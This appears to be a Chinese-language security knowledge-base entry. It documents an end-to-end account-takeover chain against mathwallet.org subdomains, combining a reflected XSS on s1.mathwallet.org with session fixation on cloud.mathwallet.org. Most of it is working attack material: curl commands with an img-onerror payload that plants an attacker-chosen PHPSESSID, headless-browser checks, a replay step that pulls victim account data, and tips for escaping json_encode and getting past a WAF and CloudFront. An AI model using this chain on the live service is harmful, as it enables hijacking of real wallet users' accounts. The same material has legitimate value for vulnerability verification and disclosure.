# s1.mathwallet.org 反射页 → 写入 Domain=.mathwallet.org 的 PHPSESSID → cloud 会话固定的闭合

## 0. 这条补的是什么（与已有条目的关系）

已有两条各自独立的实测：

- **KB 849**：`s1.mathwallet.org /index.php/apiApp/dangerUrlFilter/zzq.php?domain=` 反射型 HTML/JS 注入（`json_encode` 不转义 `<>`，响应 `text/html`，无 CSP/XFO）。
- **KB 844**：`cloud.mathwallet.org` 旧 PHP 网关接受客户端自选 `PHPSESSID`，登录后绑定身份且不轮换、原样回显；**但当时明确写了「未找到把自选会话值写入受害者浏览器的通道」**，因此只主张会话固定缺陷本身。

本条是**把两者接起来的那一环**，并做了端到端实测：反射页的 JS 可以向 `Domain=.mathwallet.org` 写自选 `PHPSESSID`（`httpOnly=false`），浏览器随后把这个值投给 `cloud.mathwallet.org`，旧网关直接采纳 → 会话固定闭合为账号接管链。

读 844 的「影响边界」一节时，以本条为准：预置通道已找到。

## 1. 前置条件

1. `s1.mathwallet.org` 可达（实测 `47.251.10.66`，nginx/1.16.1 + PHP/7.4.0），无需账号/Cookie/自定义头。
2. 该反射页以 `Content-Type: text/html` 下发且无 CSP / `X-Frame-Options`（两条都要现场确认，任一变化即失效）。
3. 受害者浏览器会打开验证者构造的 URL 并在该源执行 JS。
4. **受害者此时对 `cloud.mathwallet.org` 尚无既有会话**（已有 host-only `PHPSESSID` 时，两个同名 cookie 会同时发送，服务端取第一个，植入值未必生效）。
5. 受害者在植入之后于 `cloud.mathwallet.org` 登录（服务端把自己身份绑到该自选 ID 且不轮换，见 KB 844）。

## 2. 步骤与判据

### A) 基线：确认端点与反射位

```bash
curl -sS -D - 'https://s1.mathwallet.org/index.php/apiApp/dangerUrlFilter/zzq.php?domain=example.com'
```

期望：
```
HTTP/2 200
content-type: text/html; charset=UTF-8
cache-control: no-store, no-cache, must-revalidate
x-powered-by: PHP/7.4.0
（无 content-security-policy，无 x-frame-options）

{"success":true,"data":{"domain":"example.com","isDanger":false},"message":""}
```

判据：`text/html` + 尖括号原样回显 + 无 CSP/XFO。三项缺一就不要继续。

### B) 植入 payload（关键：自选 PHPSESSID + 域范围 .mathwallet.org）

```bash
curl -sS -D - -G \
  'https://s1.mathwallet.org/index.php/apiApp/dangerUrlFilter/zzq.php' \
  --data-urlencode "domain=<img src=x onerror='document.cookie=&#34;PHPSESSID=<CHOSEN>; domain=.mathwallet.org; path=/&#34;'>"
```

`<CHOSEN>` 用 26 位小写字母数字（如 `fixq7m2k9v4t1r6s3n8b5c0d2e`），**必须是验证者先选定、且服务端从未签发过的值**（配对 KB 844 的第 0 步）。

响应正文（节选）：
```json
{"success":true,"data":{"domain":"<img src=x onerror='document.cookie=&#34;PHPSESSID=<CHOSEN>; domain=.mathwallet.org; path=/&#34;'>","isDanger":false},"message":""}
```

### C) 浏览器侧判据（curl 只证明反射，不证明执行）

用无头 Chrome（CDP）打开 B 的 URL，断言：

```
Network.getAllCookies 中出现：
  {"name":"PHPSESSID","domain":".mathwallet.org","path":"/","httpOnly":false,"secure":false,"value":"<CHOSEN>"}
```

注意区分两个同名 cookie：
- 反射页自身响应下发的 `PHPSESSID` 是 **host-only（s1.mathwallet.org）+ HttpOnly**，`document.cookie` 读不到；
- 植入的是 **`.mathwallet.org` 域级 + 非 HttpOnly**，这才是投给 cloud 的那一个。

### D) 跨子域投递 + 服务端采纳（核心判据）

同一个 profile，**顶层导航**（不是 fetch）：

```
GET https://cloud.mathwallet.org/api/apiVpos/mine?v=1.0&lang=en
Cookie: PHPSESSID=<CHOSEN>
```

期望：`HTTP 200`，body 含

```json
{"success":true,...,"account":{"address":"<账户地址>","invite_code":"<邀请码>",...}}
```

且 `Network.requestWillBeSentExtraInfo` 里该请求的 Cookie 头**只有** `PHPSESSID=<CHOSEN>`。

阴性对照（必须做）：另一个 fresh profile 直连同一 URL、不植入 → `{"success":false,"data":{"errCode":8005},"message":"Your session has expired. Please log in again."}`，并收到新的 `Set-Cookie: PHPSESSID=...; path=/; HttpOnly`。

判据：植入组 200 + 账户数据，对照组 8005，两者都在，才算「浏览器采纳了植入值」。

### E) 补全链条（会话固定 → 接管）

1. 验证者选定 `<CHOSEN>`，通过 B 植入受害者浏览器；
2. 受害者在 `cloud.mathwallet.org` 正常登录（`POST /api/apiUser/userReg` 等，细节见 KB 844）——服务端把身份绑定到 `<CHOSEN>`，**不回写新 PHPSESSID**；
3. 验证者用同一 `<CHOSEN>` 打 `GET /api/apiVpos/mine`（或投给 `s1.mathwallet.org/index.php` + `X-Rewrite-URL: /apiVpos/mine`），拿到受害者账号数据。

## 3. 判据速查表

| 观察 | 含义 |
|---|---|
| 200 + `text/html` + 尖括号原样 | 反射位可用 |
| jar 里 `.mathwallet.org` / `httpOnly:false` 的 PHPSESSID | 植入成功 |
| 顶层导航到 cloud，响应 200 且含 `account.address` | 服务端采纳了自选会话 |
| 对照 fresh profile → `errCode 8005` | 排除了「任意值放行」 |
| `fetch(..., {credentials:'include'})` → `TypeError: Failed to fetch` | 属正常边界（见第 4 节），不代表链条不成立 |

## 4. 影响边界（务必按此表述，别夸大）

- **能做的**：在受害者浏览器中**写入**一个验证者已知的 `PHPSESSID`，作用域覆盖 `.mathwallet.org`；该值会被 cloud 旧网关采纳。
- **不能做的（已实测证否）**：
  1. 读不到现网会话——cloud/s1 真实 `PHPSESSID` 为 **HttpOnly**，反射页内 `document.cookie` 为空；
  2. 不能在 JS 内跨子域读取云端已认证响应——`cloud` 返回 `Access-Control-Allow-Origin: *` 同时 `Access-Control-Allow-Credentials: true`（非法组合），带凭据 fetch 直接 `TypeError`；不带凭据只能得到 8005。
  3. 因此不能就地「偷」响应，必须走第 E 节的「预置 → 受害者登录 → 验证者回放」路径。
- **成立的必要条件**：受害者在植入时对 cloud 无既有会话；且植入后确实在 cloud 登录过一次。这两点不满足时链条不成立，不要写成任意用户无条件接管。

## 5. 失败/误判排查

| 现象 | 原因 |
|---|---|
| 反射页 200 但标签不执行 | payload 里 JS 用了真双引号 → `json_encode` 把它转成 `\"`，JS 语法被打断。改用 HTML 实体 `&#34;`（HTML 解析器先解码再交给 JS），或改用反引号模板串 |
| 属性被截断 | HTML 属性必须用单引号；双引号会被 `json_encode` 转义 |
| query 里被 WAF/代理吃掉 | `<` `>` `&` `#` 一律 URL-encode；curl 用 `--data-urlencode` |
| jar 里只有 host-only 的 PHPSESSID | `domain=.mathwallet.org` 拼错，或漏了前导点；也可能中间层改写了 `document.cookie` 赋值 |
| 植入成功但 cloud 仍 8005 | 该浏览器已有 cloud host-only 会话（服务端取第一个 cookie）；或植入值本身不是「从未签发过的新值」；或目标已启用 strict mode / 登录后轮换 |
| 从反射页 fetch cloud 失败 | 预期行为（ACAO:\* + ACAC:true），不是缺陷消失 |
| 直连得到停服公告页 | cloud 公网 DNS 走 CloudFront，需 `--connect-to`/raw CONNECT 直打源站并保持 SNI |

## 6. 复用价值

「子域上有以 `text/html` 下发的反射点 + 主域 PHP 会话接受客户端自选 ID」这一组合，是一类可复用的会话固定闭合手法。检查顺序建议固定为：

1. 主域是否有可预置的域级 cookie（`Domain=.父域`、非 HttpOnly）；
2. 服务端是否采纳客户端自选会话、登录后是否轮换（看 `data.sessionID` 回显与 `Set-Cookie`）；
3. 用顶层导航而非 fetch 做投递（绕开 CORS），并永远带一个 fresh-profile 阴性对照。
